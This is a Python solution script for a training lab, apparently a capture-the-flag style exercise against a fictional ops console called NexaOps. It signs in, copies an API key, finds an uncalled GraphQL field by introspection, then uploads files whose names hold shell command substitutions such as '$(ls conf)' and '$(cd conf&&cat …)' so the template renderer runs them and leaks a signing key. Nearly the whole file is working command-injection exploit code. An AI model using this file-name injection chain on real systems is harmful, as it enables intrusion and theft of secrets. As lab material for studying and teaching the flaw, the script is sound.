#!/usr/bin/env python3
"""Lab 62 solution: a configuration template whose file library name the renderer runs.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen through the login page and copies the API key from My account. Introspection shows
renderConfigTemplate(documentId, host), which renders a template from the file library; the console never calls
it. The script uploads templates on the Files page like a browser — the library keeps the browser's file name,
minus any directory — reads their document ids from the Files page and renders them. The renderer pastes the
stored name between double quotes into a BusyBox ash command line, so a $( ) in the name runs and sed's error
shows its output: first the conf folder, then the template signing key. Finally it deletes its uploads.
Standard library only.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
USER, HOST = "marcus.chen", "app-01"
TEMPLATE = b"# managed by NexaOps\nserver_name {{fqdn}};\n# {{host}} at {{site}}\n"
RENDER = ("query($d: ID!, $h: String!) { renderConfigTemplate(documentId: $d, host: $h) "
          "{ template output exitCode } }")


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


class Browser:
    """A signed-in NexaOps session (cookie jar), used the way a browser uses the pages."""

    def __init__(self, base: str):
        self.base = base
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        token = self.token(self.get("/login"))
        form = urllib.parse.urlencode({"username": USER, "password": PASSWORD, "csrf_token": token}).encode()
        self.opener.open(f"{base}/login", data=form, timeout=30)
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', self.get("/account"))
        if not match:
            fail(f"could not sign in as {USER}")
        self.key = match.group(1)

    def get(self, path: str) -> str:
        return self.opener.open(self.base + path, timeout=30).read().decode("utf-8", "replace")

    @staticmethod
    def token(page: str) -> str:
        return next(g for g in CSRF.search(page).groups() if g)

    def upload(self, name: str, content: bytes) -> int:
        """Files → Operations → Upload, then the new document's id from the Files page."""
        token = self.token(self.get("/files?folder=Operations"))
        boundary = uuid.uuid4().hex
        parts = [f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"\r\n\r\n{value}\r\n'.encode()
                 for field, value in (("csrf_token", token), ("folder", "Operations"), ("description", "nginx site"))]
        parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename="{name}"\r\n'
                     "Content-Type: text/plain\r\n\r\n".encode() + content + b"\r\n")
        body = b"".join(parts) + f"--{boundary}--\r\n".encode()
        request = urllib.request.Request(f"{self.base}/files/upload", data=body, method="POST",
                                         headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
        page = self.opener.open(request, timeout=30).read().decode("utf-8", "replace")
        ids = [int(doc) for doc, shown in re.findall(r'href="/files/(\d+)/download">([^<]*)</a>', page)
               if html.unescape(shown) == name]
        if not ids:
            fail(f"upload of {name!r} refused")
        return max(ids)

    def delete(self, doc: int) -> None:
        token = self.token(self.get("/files?folder=Operations"))
        self.opener.open(f"{self.base}/files/{doc}/delete",
                         data=urllib.parse.urlencode({"csrf_token": token}).encode(), timeout=30)


def graphql(base: str, key: str, query: str, variables: dict | None = None):
    """POST /graphql. Returns (data, first error message or None)."""
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    request = urllib.request.Request(f"{base}/graphql", data=body, method="POST",
                                     headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            reply = json.loads(response.read())
    except urllib.error.HTTPError as exc:
        reply = json.loads(exc.read() or b"{}")
    errors = reply.get("errors") or ([reply["error"]] if isinstance(reply.get("error"), dict) else [])
    return reply.get("data"), (errors[0].get("message") if errors else None)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    browser = Browser(base)
    print(f"[+] signed in as {USER}; API key copied from My account")

    # 1. The way in: a field in the schema that the console never calls.
    data, error = graphql(base, browser.key, '{ __type(name: "Query") { fields { name description } } }')
    if error:
        fail(f"introspection refused: {error}")
    field = next((f for f in data["__type"]["fields"] if f["name"] == "renderConfigTemplate"), None)
    if field is None:
        fail("renderConfigTemplate is not in the schema")
    print(f"[+] renderConfigTemplate: {field['description']}")

    uploads: list[int] = []

    def render(name: str) -> dict:
        doc = browser.upload(name, TEMPLATE)
        uploads.append(doc)
        data, error = graphql(base, browser.key, RENDER, {"d": str(doc), "h": HOST})
        if error:
            fail(f"renderConfigTemplate refused: {error}")
        return {"doc": doc, **data["renderConfigTemplate"]}

    try:
        # 2. A normal template from the Files page, rendered for a host.
        result = render("nginx-site-review.tmpl")
        print(f"[+] document {result['doc']} rendered for {HOST}: {result['output'].splitlines()[1]!r}")

        # 3. The library keeps the browser's file name; the renderer runs it through the shell.
        result = render("t$(ls conf).tmpl")
        names = re.findall(r"[\w.-]+\.(?:key|conf)", result["output"])
        print(f"[+] document {result['doc']} ('t$(ls conf).tmpl'): {result['output'].strip()!r}")
        key_file = next((name for name in names if name.endswith(".key")), None)
        if key_file is None:
            fail("no key file in conf")

        # 4. A name cannot hold a / (the library drops directories), so change into conf first.
        result = render(f"t$(cd conf&&cat {key_file}).tmpl")
        match = re.search(r"tpk-[0-9a-f]{24}", result["output"])
        if match is None:
            fail(f"no key in the rendering: {result['output'].strip()!r}")
        print(f"[+] template signing key: {match.group(0)}")
    finally:
        for doc in uploads:                                # leave the library as it was
            browser.delete(doc)


if __name__ == "__main__":
    main()
